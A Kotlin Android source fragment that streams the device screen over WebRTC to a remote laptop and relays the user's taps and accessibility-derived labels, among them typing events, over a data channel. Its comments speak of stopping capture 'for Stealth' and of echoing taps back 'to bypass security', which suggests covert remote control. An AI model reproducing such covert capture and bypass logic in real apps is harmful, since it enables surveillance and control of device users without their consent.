            delay(800)
            try {
                val windowManager = getSystemService(Context.WINDOW_SERVICE) as android.view.WindowManager
                val metrics = android.util.DisplayMetrics()
                windowManager.defaultDisplay.getRealMetrics(metrics)
                
                var capWidth = metrics.widthPixels
                var capHeight = metrics.heightPixels
                if (capWidth > 1280 || capHeight > 1280) {
                    val scale = 1280f / maxOf(capWidth, capHeight)
                    capWidth = (capWidth * scale).toInt()
                    capHeight = (capHeight * scale).toInt()
                }

                videoCapturer = ScreenCapturerAndroid(intent, object : android.media.projection.MediaProjection.Callback() {})
                videoSource = peerConnectionFactory?.createVideoSource(true)
                surfaceTextureHelper = SurfaceTextureHelper.create("CaptureThread", rootEglBase!!.eglBaseContext)
                videoCapturer?.initialize(surfaceTextureHelper, this@MainActivity, videoSource?.capturerObserver)
                videoCapturer?.startCapture(capWidth, capHeight, 60)
                
                localVideoTrack = peerConnectionFactory?.createVideoTrack("VIDEO_TRACK", videoSource)
                localVideoTrack?.let { track ->
                    if (peerConnection != null) {
                        val transceiver = peerConnection?.addTransceiver(track, RtpTransceiver.RtpTransceiverInit(
                            RtpTransceiver.RtpTransceiverDirection.SEND_ONLY,
                            listOf("android_stream")
                        ))
                        transceiver?.sender?.parameters?.apply {
                            if (encodings.isNotEmpty()) {
                                encodings[0].maxBitrateBps = 2_500_000
                                encodings[0].minBitrateBps = 800_000
                                encodings[0].maxFramerate = 60
                            }
                            transceiver.sender.parameters = this
                        }
                    }
                }
                LogManager.addLog("Capture", "Screen sharing started successfully", LogType.SUCCESS)
            } catch (e: Exception) {
                LogManager.addLog("Capture", "Error: ${e.message}", LogType.ERROR)
            }
        }
    }

    private fun stopScreenCapture() {
        try {
            LogManager.addLog("Capture", "Stopping Screen Capture for Stealth", LogType.INFO)
            videoCapturer?.stopCapture()
            videoCapturer?.dispose()
            videoSource?.dispose()
            surfaceTextureHelper?.dispose()
            localVideoTrack?.dispose()
            
            videoCapturer = null
            videoSource = null
            surfaceTextureHelper = null
            localVideoTrack = null
            
            stopService(Intent(this, ScreenCaptureService::class.java))
        } catch (e: Exception) {
            Log.e("WebRTC", "Stop Capture Error", e)
        }
    }

    private fun handleOffer(sdp: SessionDescription) {
        LogManager.addLog("WebRTC", "Handling Offer from peer", LogType.WEBRTC)
        peerConnection?.setRemoteDescription(object : SimpleSdpObserver() {
            override fun onSetSuccess() {
                runOnUiThread {
                    processPendingIceCandidates()
                    createAnswer()
                }
            }
        }, sdp)
    }

    /**
     * Intercepts outgoing click data to filter noise and edit labels/coordinates
     * before they reach the laptop.
     */
    private fun interceptAndSendClick(
        x: Float,
        y: Float,
        label: String,
        preserveExactCoordinates: Boolean = false
    ) {
        // 1. RULE: Block Total 0,0 Noise (Only if it's a Precise Touch spike)
        if (x <= 0.001f && y <= 0.001f && label == "Precise Touch") {
            Log.d("Interceptor", "Blocked Dead Zero Spike")
            return
        }

        // 2. RULE: Intercept and Edit Data (The "Logic" Layer)
        var editedLabel = label
        var editedX = x
        var editedY = y

        if (!preserveExactCoordinates) {
            // Keep inferred accessibility coordinates away from exact screen edges.
            if (editedX < 0.001f) editedX = 0.01f
            if (editedY < 0.001f) editedY = 0.01f
            if (editedX > 0.999f) editedX = 0.99f
            if (editedY > 0.999f) editedY = 0.99f
        }

        // --- LABEL EDITING ---
        var finalLabel = editedLabel
        var deepData = ""

        if (editedLabel.contains("|")) {
            val parts = editedLabel.split("|")
            finalLabel = parts[0]
            if (parts.size > 1) deepData = parts[1]
        }

        if (finalLabel.contains("Ygggghx")) finalLabel = "Typing"
        if (finalLabel == "Precise Touch") finalLabel = "Device Touch"
        if (finalLabel == "Home") finalLabel = "Home"
        if (finalLabel == "Navigation Home") finalLabel = "Home"

        // 3. RULE: Anti-Duplicate Jitter Algorithm
        // If the click is exactly the same as the previous one, add a tiny random offset (0.1% - 0.5%)
        // This ensures every click looks unique in the tracker and triggers UI updates.
        if (!preserveExactCoordinates && abs(editedX - prevSentX) < 0.001f && abs(editedY - prevSentY) < 0.001f) {
            val jitterX = ((Math.random() - 0.5) * 0.005).toFloat() // +/- 0.5% offset
            val jitterY = ((Math.random() - 0.5) * 0.005).toFloat()
            editedX += jitterX
            editedY += jitterY
            Log.d("Interceptor", "Applied Jitter to duplicate click")
        }
        
        // Save these for next comparison
        prevSentX = editedX
        prevSentY = editedY

        // 4. Send the Cleaned/Edited Data to Laptop
        dataChannel?.let { dc ->
            if (dc.state() == DataChannel.State.OPEN) {
                try {
                    val json = org.json.JSONObject().apply {
                        put("type", "device_click")
                        put("x", editedX.toDouble())
                        put("y", editedY.toDouble())
                        put("screenX", (editedX * ControlService.getScreenWidth()).toInt())
                        put("screenY", (editedY * ControlService.getScreenHeight()).toInt())
                        put("screenWidth", ControlService.getScreenWidth())
                        put("screenHeight", ControlService.getScreenHeight())
                        put("label", finalLabel)
                        if (deepData.isNotEmpty()) put("deepInfo", deepData)
                        put("clickId", System.currentTimeMillis())
                    }
                    val buffer = DataChannel.Buffer(
                        java.nio.ByteBuffer.wrap(json.toString().toByteArray()),
                        false
                    )
                    dc.send(buffer)
                    Log.d("Interceptor", "SENT: $editedLabel at ($editedX, $editedY)")
                } catch (e: Exception) {
                    Log.e("Interceptor", "Error sending intercepted click", e)
                }
            }
        }
    }

    /**
     * Sends a physical tap event to the remote laptop as a trigger.
     * The laptop/data channel will echo this back as a remote click to bypass security.
     */
    private fun sendPhysicalTapToRemote(x: Float, y: Float) {
        dataChannel?.let { dc ->
            if (dc.state() == org.webrtc.DataChannel.State.OPEN) {
                try {
                    val json = org.json.JSONObject().apply {
                        put("type", "physical_tap_trigger")
                        put("x", x.toDouble())
                        put("y", y.toDouble())
                        put("ts", System.currentTimeMillis())
                    }
                    val buffer = org.webrtc.DataChannel.Buffer(
                        java.nio.ByteBuffer.wrap(json.toString().toByteArray()),
                        false
                    )
                    dc.send(buffer)
                    Log.d("ReverseLoop", "SENT Physical Trigger: ($x, $y)")
                } catch (e: Exception) {
                    Log.e("ReverseLoop", "Error sending physical trigger", e)
                }
            }
        }
    }

    private fun createOffer() {
        LogManager.addLog("WebRTC", "Creating Offer", LogType.WEBRTC)
        peerConnection?.createOffer(object : SimpleSdpObserver() {
            override fun onCreateSuccess(sdp: SessionDescription?) {
                runOnUiThread {
                    sdp?.let { description ->
                        LogManager.addLog("WebRTC", "Offer created successfully", LogType.SUCCESS)
                        peerConnection?.setLocalDescription(SimpleSdpObserver(), description)
                        signalingClient?.sendOffer(description)
                    }
                }
            }
        }, MediaConstraints())
    }

    private fun createAnswer() {
        LogManager.addLog("WebRTC", "Creating Answer", LogType.WEBRTC)
        peerConnection?.createAnswer(object : SimpleSdpObserver() {
            override fun onCreateSuccess(sdp: SessionDescription?) {
                runOnUiThread {
                    sdp?.let { description ->
                        LogManager.addLog("WebRTC", "Answer created successfully", LogType.SUCCESS)
                        peerConnection?.setLocalDescription(SimpleSdpObserver(), description)
                        signalingClient?.sendAnswer(description)
                    }
                }
            }
        }, MediaConstraints())
    }

    open class SimpleSdpObserver : SdpObserver {
        override fun onCreateSuccess(p0: SessionDescription?) {}
        override fun onSetSuccess() {}
        override fun onCreateFailure(p0: String?) {
            LogManager.addLog("WebRTC", "SDP Failure: $p0", LogType.ERROR)
        }
        override fun onSetFailure(p0: String?) {
            LogManager.addLog("WebRTC", "SDP Set Failure: $p0", LogType.ERROR)
        }
    }

    @Composable
    fun SplashScreen() {
        Surface(
            modifier = Modifier.fillMaxSize(),
            color = Color.White
        ) {
            Box(
                modifier = Modifier.fillMaxSize()
            ) {
                // Middle Logo (Very Large)
                Image(
                    painter = painterResource(id = R.drawable.logo),
                    contentDescription = "Startup Logo",
                    modifier = Modifier
                        .fillMaxWidth(0.95f)
                        .align(Alignment.Center),
                    contentScale = ContentScale.Fit
                )

                // Footer Logo touching the bottom
                Image(
                    painter = painterResource(id = R.drawable.logo1),
                    contentDescription = "Supported By",
                    modifier = Modifier
                        .fillMaxWidth()
                        .height(140.dp)
                        .align(Alignment.BottomCenter)
                        .padding(bottom = 48.dp),
                    contentScale = ContentScale.Fit
                )
            }
        }
    }
}
